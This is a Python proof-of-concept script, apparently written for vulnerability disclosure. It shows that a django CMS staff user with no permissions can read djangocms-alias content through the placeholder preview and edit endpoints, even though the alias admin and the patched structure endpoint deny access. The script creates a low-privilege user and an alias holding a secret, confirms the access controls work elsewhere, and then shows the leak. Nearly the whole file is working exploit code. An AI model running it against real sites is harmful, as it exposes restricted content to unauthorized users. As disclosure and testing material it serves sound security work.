"""Proof: a staff user with NO permissions reads a djangocms-alias AliasContent (and its plugin
content) through django CMS's /admin/cms/placeholder/object/<ct>/preview|edit/<id>/ endpoints,
although the alias admin denies him (403) and the structure endpoint fixed in 5.0.9 returns 404.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, uuid, html, http.cookiejar, urllib.request, urllib.parse, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8000').rstrip('/')
ADMIN_PW = 'Local-test-only-0001!'
TAG = uuid.uuid4().hex[:10]
SECRET = 'PROBE-SECRET-' + uuid.uuid4().hex


def fail(msg):
    print('FAIL:', msg)
    print('PROOF: FAILED')
    sys.exit(1)


class Session:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))

    def csrf(self):
        for c in self.cj:
            if c.name == 'csrftoken':
                return c.value
        self.req('/en/admin/login/')
        for c in self.cj:
            if c.name == 'csrftoken':
                return c.value

    def req(self, path, data=None):
        headers = {'Referer': BASE + '/en/admin/'}
        if data is not None:
            data = dict(data)
            data.setdefault('csrfmiddlewaretoken', self.csrf())
            data = urllib.parse.urlencode(data, doseq=True).encode()
        r = urllib.request.Request(BASE + path, data=data, headers=headers)
        try:
            resp = self.op.open(r, timeout=60)
            return resp.status, resp.read().decode('utf-8', 'replace'), resp.url
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace'), BASE + path

    def login(self, user, pw):
        self.req('/en/admin/login/')
        st, body, url = self.req('/en/admin/login/?next=/en/admin/',
                                 {'username': user, 'password': pw, 'next': '/en/admin/'})
        return st == 200 and '/login/' not in url


def form_inputs(body):
    """Collect current values of a Django admin change form (inputs, checked boxes, selected options)."""
    data = {}
    for m in re.finditer(r'<input\b[^>]*>', body):
        tag = m.group(0)
        name = re.search(r'name="([^"]+)"', tag)
        if not name:
            continue
        name = name.group(1)
        typ = (re.search(r'type="([^"]+)"', tag) or [None, 'text'])[1]
        val = re.search(r'value="([^"]*)"', tag)
        val = html.unescape(val.group(1)) if val else ''
        if typ in ('checkbox', 'radio'):
            if 'checked' in tag:
                data.setdefault(name, []).append(val or 'on')
        elif typ not in ('submit', 'button', 'file'):
            data.setdefault(name, []).append(val)
    return data


# ---------------------------------------------------------------- setup (as superuser)
admin = Session()
if not admin.login('siteadmin', ADMIN_PW):
    fail('cannot log in as siteadmin for setup')

# 1. a brand-new staff user with no permissions and no groups
uname, upw = 'probe_' + TAG, 'Probe-pw-' + uuid.uuid4().hex
st, body, url = admin.req('/en/admin/auth/user/add/', {
    'username': uname, 'password1': upw, 'password2': upw, 'usable_password': 'true', '_continue': '1'})
m = re.search(r'/auth/user/(\d+)/change/', url)
if not m:
    fail('could not create user (%s)' % url)
uid = m.group(1)
st, body, _ = admin.req('/en/admin/auth/user/%s/change/' % uid)
data = form_inputs(body)
data['is_staff'] = ['on']
data['is_active'] = ['on']
data.pop('is_superuser', None)
data.pop('user_permissions', None)
data.pop('groups', None)
data['_continue'] = ['1']
data.pop('csrfmiddlewaretoken', None)
admin.req('/en/admin/auth/user/%s/change/' % uid, data)
low = Session()
if not low.login(uname, upw):
    fail('new staff user cannot log in')
print('[setup] staff user %s (no permissions) created' % uname)

# 2. a category + alias with a Note plugin holding the secret
st, body, url = admin.req('/en/admin/djangocms_alias/category/add/?language=en',
                          {'name': 'ProbeCat ' + TAG, '_continue': '1'})
m = re.search(r'/category/(\d+)/change/', url)
if not m:
    fail('could not create category (%s)' % url)
cat_id = m.group(1)
alias_name = 'Probe alias ' + TAG
st, body, url = admin.req('/en/admin/djangocms_alias/alias/add/?language=en', {
    'content__name': alias_name, 'content__language': 'en', 'initial-content__language': 'en',
    'category': cat_id, 'site': '', '_save': '1'})
st, body, _ = admin.req('/en/admin/djangocms_alias/alias/?' + urllib.parse.urlencode({'q': TAG, 'language': 'en'}))
links = re.findall(r'/en/admin/cms/placeholder/object/(\d+)/preview/(\d+)/', body)
if len(links) != 1:
    fail('could not locate the new alias content preview link: %r' % links)
ct_id, ac_id = links[0]
obj = '/en/admin/cms/placeholder/object/%s/%%s/%s/' % (ct_id, ac_id)
st, body, _ = admin.req(obj % 'structure')
ph = re.findall(r'"placeholder_id": (\d+)', body) or re.findall(r'cms-placeholder-(\d+)', body)
if st != 200 or not ph:
    fail('could not find alias placeholder (status %s)' % st)
ph = ph[0]
q = urllib.parse.urlencode({'placeholder_id': ph, 'plugin_type': 'NotePlugin', 'plugin_language': 'en',
                            'plugin_position': 1, 'cms_path': obj % 'edit'})
st, body, _ = admin.req('/en/admin/cms/placeholder/add-plugin/?' + q, {'body': SECRET})
st, body, _ = admin.req(obj % 'preview')
if SECRET not in body:
    fail('setup: secret not visible to superuser in alias preview (status %s)' % st)
print('[setup] alias content ct=%s id=%s contains secret %s' % (ct_id, ac_id, SECRET))

# ---------------------------------------------------------------- controls: the rule holds elsewhere
ok = True
st, body, _ = low.req('/en/admin/djangocms_alias/alias/')
print('[control] low user alias changelist -> %s' % st); ok &= st == 403
st, body, _ = low.req('/en/admin/djangocms_alias/aliascontent/%s/change/' % ac_id)
print('[control] low user aliascontent change view -> %s (secret leaked: %s)' % (st, SECRET in body)); ok &= SECRET not in body and st in (302, 403, 404)
st, body, _ = low.req(obj % 'structure')
print('[control] low user structure endpoint (fixed in 5.0.9) -> %s (secret leaked: %s)' % (st, SECRET in body)); ok &= SECRET not in body and st == 404
anon = Session()
st, body, url = anon.req(obj % 'preview')
print('[control] anonymous preview -> %s %s (secret leaked: %s)' % (st, url, SECRET in body)); ok &= SECRET not in body
if not ok:
    fail('control did not behave as expected')

# ---------------------------------------------------------------- the gap
leaked = []
for ep in ('preview', 'edit'):
    st, body, url = low.req(obj % ep)
    hit = SECRET in body
    print('[gap] low user %s endpoint -> %s %s (secret leaked: %s)' % (ep, st, url, hit))
    if hit:
        leaked.append(ep)
if not leaked:
    fail('no leak observed')
print('PROOF: OK')
sys.exit(0)
